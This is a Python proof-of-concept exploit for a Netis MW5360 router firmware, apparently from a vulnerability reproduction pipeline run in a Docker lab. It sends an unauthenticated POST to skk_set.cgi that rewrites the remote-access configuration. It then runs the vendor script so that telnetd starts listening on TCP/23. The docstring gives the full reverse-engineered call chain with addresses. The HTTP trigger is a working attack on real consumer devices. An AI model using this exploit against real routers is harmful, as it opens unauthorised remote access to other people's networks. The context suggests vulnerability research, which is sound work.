#!/usr/bin/env python3
"""VULN-mw5360-84 - Netis Systems MW5360 V1.0.1.7563: unauthenticated remote
access configuration change enables the telnet service (CWE-306).

Chain (static):
  * unauthenticated POST /cgi-bin/skk_set.cgi with the skk_set table entry
    `remote_set` (setter table 0x43b2a0, entry 32 {name="remote_set",
    h1=0, h2=0, w3=ex_remoteAccess}); setTblList() writes the MIB fields
    (remoteTelnet = oid 0x2dc, a {int port, int flags} struct; the form
    value is "port,flags"), then loop_set (0x4193b4) sees entry[2]==0 &&
    entry[3] != 0 and calls shell_exec(ex_remoteAccess).
  * ex_remoteAccess is a libapmib symbol whose value is the string
    "/bin/script/remoteAccess.sh" (the relocation at 0x43b52c fills the
    w3 slot of entry 32 at load time).
  * /bin/script/remoteAccess.sh is a symlink to the vendor ELF
    /bin/script/cscripts (MIPS32-LE, uClibc, 173 KB). Invoked as
    remoteAccess.sh it runs call_remote_access (0x4026d8): it walks the
    per-service remote-access OIDs, builds iptables rules, and at the end
    reads remoteTelnet (oid 0x2dc) and, if its flags word (fp+0x3c) is
    non-zero, runs:

        killall telnetd > /dev/null 2>&1         ; 0x402dd0
        telnetd                                  ; 0x402e00

    (telnetd binary is /usr/sbin/telnetd; it listens on TCP/23).

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/remoteAccess.sh
cannot be executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel
binfmt magic requires 0), so the shell_exec that the skk_set call makes
fails with an exec-format error, and the iptables helper binaries do not
run under this lab's binfmt either.  The PoC therefore invokes the very
same vendor script directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 15 \
        /qemu-mipsel-static /bin/script/remoteAccess.sh

which is the same exec loop_set (0x4193b4 -> shell_exec) performs on the
device.  What is verified dynamically is the security-relevant effect:
with the shipped default remoteTelnet "0 0" the script starts nothing;
after an unauthenticated remote_set POST sets remoteTelnet to "23 3",
running the script starts telnetd and TCP/23 is LISTENing.

Checks (all must hold for PASS):
  1. baseline: no TCP/23 listener and no telnetd process in the container;
  2. no session: skk_get routerState login_flag=0 (no Cookie sent);
  3. control: remoteAccess.sh run with the default remoteTelnet ("0 0")
     starts no telnetd and opens no TCP/23;
  4. trigger: unauthenticated POST skk_set.cgi
     remote_set=1&app=remote_access&wl_link=0&remoteTelnet=23,3
     returns ["SUCCESS"];
  5. skk_get reflects remoteTelnet == "23 3" (proves the write landed);
  6. trigger: remoteAccess.sh run again -> telnetd process present and
     TCP/23 (0x0017) is in LISTEN state.

Usage:
    python3 poc/vuln-mw5360-84-unauth-remoteset-telnetd.py --target http://127.0.0.1:56674
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-84-unauth-remoteset-telnetd.py --target 127.0.0.1 --port 56674
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
SCRIPT = "/bin/script/remoteAccess.sh"
QEMU = "/qemu-mipsel-static"
TELNET_PORT_HEX = ":0017 "


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_remote_access_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "15",
                            QEMU, SCRIPT], capture_output=True, timeout=50)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def tcp23_listening(container):
    """True if TCP/23 is in LISTEN (0A) state inside the container."""
    rc, out = dexe(container, "cat /proc/net/tcp /proc/net/tcp6 2>/dev/null")
    for line in out.splitlines():
        parts = line.split()
        # sl local_address rem_address st ...
        if len(parts) >= 4 and TELNET_PORT_HEX in (parts[1] + " ") and parts[3] == "0A":
            return True, line.strip()
    return False, "no :0017 LISTEN"


def telnetd_procs(container):
    """Return the telnetd /usr/sbin/telnetd process lines from ps (observer excluded)."""
    rc, out = dexe(container, "ps")
    hits = []
    for line in out.splitlines():
        if "/usr/sbin/telnetd" in line and "/hostbin/busybox sh -c" not in line:
            hits.append(line.strip())
    return hits


def post_remote(base, port_flags):
    body = urllib.parse.urlencode({
        "remote_set": "1", "app": "remote_access", "wl_link": "0",
        "remoteTelnet": port_flags,
    }).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: nothing listening on TCP/23, no telnetd process
    l23, l23_ev = tcp23_listening(container)
    tp = telnetd_procs(container)
    checks.add("baseline: no TCP/23 LISTEN and no telnetd process",
               (not l23) and (not tp),
               "listen23=%s procs=%d %s" % (l23, len(tp), l23_ev))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: remoteAccess.sh with the shipped default remoteTelnet "0 0"
    rc, sout = run_remote_access_sh(container)
    l23, l23_ev = tcp23_listening(container)
    tp = telnetd_procs(container)
    checks.add("control: remoteAccess.sh with default remoteTelnet (0 0) starts no telnetd / no TCP/23",
               (not l23) and (not tp),
               "listen23=%s procs=%d" % (l23, len(tp)))

    # 4) trigger: unauthenticated skk_set remote_set writes remoteTelnet
    st, body = post_remote(base, "23,3")
    checks.add("trigger: unauth POST skk_set.cgi remote_set=1 remoteTelnet=23,3 -> SUCCESS",
               st == 200 and "SUCCESS" in body,
               "HTTP %d body=%r" % (st, body.strip()[:60]))

    # 5) the MIB value really changed (skk_get reflects remoteTelnet "23 3")
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"remoteTelnet"\s*:\s*"([^"]*)"', body)
    rv = m.group(1) if m else "?"
    checks.add("MIB: skk_get routerState shows remoteTelnet '23 3'",
               rv == "23 3", "remoteTelnet=%r" % rv)

    # 6) trigger: run remoteAccess.sh -> telnetd process + TCP/23 LISTEN
    rc, sout = run_remote_access_sh(container)
    print("remoteAccess.sh output tail: %r" % sout[-300:])
    l23, l23_ev = tcp23_listening(container)
    tp = telnetd_procs(container)
    checks.add("trigger: remoteAccess.sh now starts telnetd and TCP/23 is LISTEN",
               l23 and bool(tp),
               "listen23=%s procs=%d first=%r" % (l23, len(tp), tp[0][:80] if tp else ""))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s remote_set=1&app=remote_access&wl_link=0&remoteTelnet=23,3 -> SUCCESS; skk_get shows "
          "remoteTelnet '23 3' (login_flag=0); running remoteAccess.sh (lab: /qemu-mipsel-static, as loop_set "
          "shell_exec(ex_remoteAccess) does on device) started telnetd with TCP/23 LISTEN; baseline and "
          "default-'0 0' control started nothing" % SET_PATH)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
